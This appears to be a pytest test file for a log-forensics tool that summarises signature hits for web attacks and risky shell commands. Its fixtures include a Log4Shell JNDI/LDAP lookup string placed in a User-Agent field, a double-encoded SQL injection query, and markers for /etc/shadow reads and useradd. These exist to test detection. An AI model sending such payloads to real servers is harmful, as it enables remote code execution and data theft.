"""
Tests for the Signature hits summary (src/signatures.py).   Run with:   python -m pytest -q
"""
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import config  # noqa: E402
from src import database, parsers, pipeline, signatures, validate  # noqa: E402


def _case(tmp_path_factory, sources):
    saved = {name: getattr(config, name) for name in validate.PATH_SETTINGS}
    validate._point_config_at(tmp_path_factory.mktemp("case"))
    pipeline.ingest(sources, verbose=False)
    conn = database.connect()
    return conn, saved


def _restore(conn, saved):
    conn.close()
    for name, value in saved.items():
        setattr(config, name, value)


@pytest.fixture(scope="module")
def hits(tmp_path_factory):
    conn, saved = _case(tmp_path_factory, [config.SAMPLE_LOGS_DIR / "scenario1_ssh_bruteforce",
                                           config.SAMPLE_LOGS_DIR / "scenario2_web_exploit"])
    yield signatures.signature_hits(conn)
    _restore(conn, saved)


def _web(hits, key):
    return next(r for r in hits["web"] if r["key"] == key)


def _matched(example):
    a, b = example["span"]
    return example["text"][a:b]


def test_every_web_signature_is_listed_in_a_fixed_order(hits):
    assert [r["key"] for r in hits["web"]] == [name for name, _ in parsers.ATTACK_PATTERNS]
    assert hits["checked"]["web"] == 6
    for r in hits["web"]:
        assert r["total"] == r["answered"] + r["failed"]
        assert len(r["examples"]) <= signatures.EXAMPLES
    assert _web(hits, "log4shell")["total"] == 0


def test_web_hits_show_the_exact_matched_text(hits):
    sqli = _web(hits, "sqli")
    assert sqli["total"] >= 1 and sqli["mitre"] == "T1190"
    ex = sqli["examples"][0]
    assert ex["where"] == "URL" and "' or" in _matched(ex).lower()
    assert "%27" in ex["encoded_from"]               # shown as written, before URL-decoding
    shell = _web(hits, "webshell")
    assert shell["answered"] >= 1 and "203.0.113.99" in shell["ips"]
    assert ".php" in _matched(shell["examples"][0])
    assert _matched(_web(hits, "lfi")["examples"][0]) == "../"


def test_answered_requests_come_first(hits):
    for r in hits["web"]:
        ok = [200 <= (e["status"] or 0) < 300 for e in r["examples"]]
        assert ok == sorted(ok, reverse=True)


def test_risky_commands_highlight_the_signature(hits):
    by_mitre = {r["mitre"]: r for r in hits["commands"]}
    shadow = by_mitre["T1003.008"]
    assert shadow["users"] == ["deploy"] and shadow["hosts"] == ["bastion01"]
    assert _matched(shadow["examples"][0]) == "/etc/shadow"
    assert _matched(by_mitre["T1136.001"]["examples"][0]) == "useradd"
    assert hits["totals"]["command_hits"] == sum(r["count"] for r in hits["commands"])


def test_log4shell_in_the_user_agent_and_double_encoding(tmp_path_factory):
    logs = tmp_path_factory.mktemp("logs")
    (logs / "access.log").write_text(
        '198.51.100.7 - - [09/Oct/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 10 "-" '
        '"${jndi:ldap://198.51.100.7/a}"\n'
        '198.51.100.7 - - [09/Oct/2026:10:00:05 +0000] "GET /item?id=1%2527%2520OR%25201=1 HTTP/1.1" '
        '404 10 "-" "curl/8"\n', encoding="utf-8")
    conn, saved = _case(tmp_path_factory, [logs])
    try:
        hits = signatures.signature_hits(conn)
    finally:
        _restore(conn, saved)
    ex = _web(hits, "log4shell")["examples"][0]
    assert ex["where"] == "User-Agent" and _matched(ex).startswith("${jndi:")
    sqli = _web(hits, "sqli")
    assert sqli["failed"] == 1 and sqli["answered"] == 0
    assert "%2527" in sqli["examples"][0]["encoded_from"]
    assert hits["totals"]["answered"] == 1 and hits["totals"]["ips"] == 1


def test_long_text_is_clipped_around_the_match():
    text = "a" * 500 + "UNION SELECT" + "b" * 500
    cut, a, b = signatures._clip(text, 500, 512)
    assert len(cut) <= signatures.CLIP + 2 and cut[a:b] == "UNION SELECT"
    assert signatures._clip("short", 0, 5) == ("short", 0, 5)


def test_an_empty_case_has_no_hits(tmp_path_factory):
    conn, saved = _case(tmp_path_factory, [])
    try:
        hits = signatures.signature_hits(conn)
    finally:
        _restore(conn, saved)
    assert hits["totals"] == {"web_hits": 0, "answered": 0, "ips": 0, "command_hits": 0}
    assert hits["commands"] == []
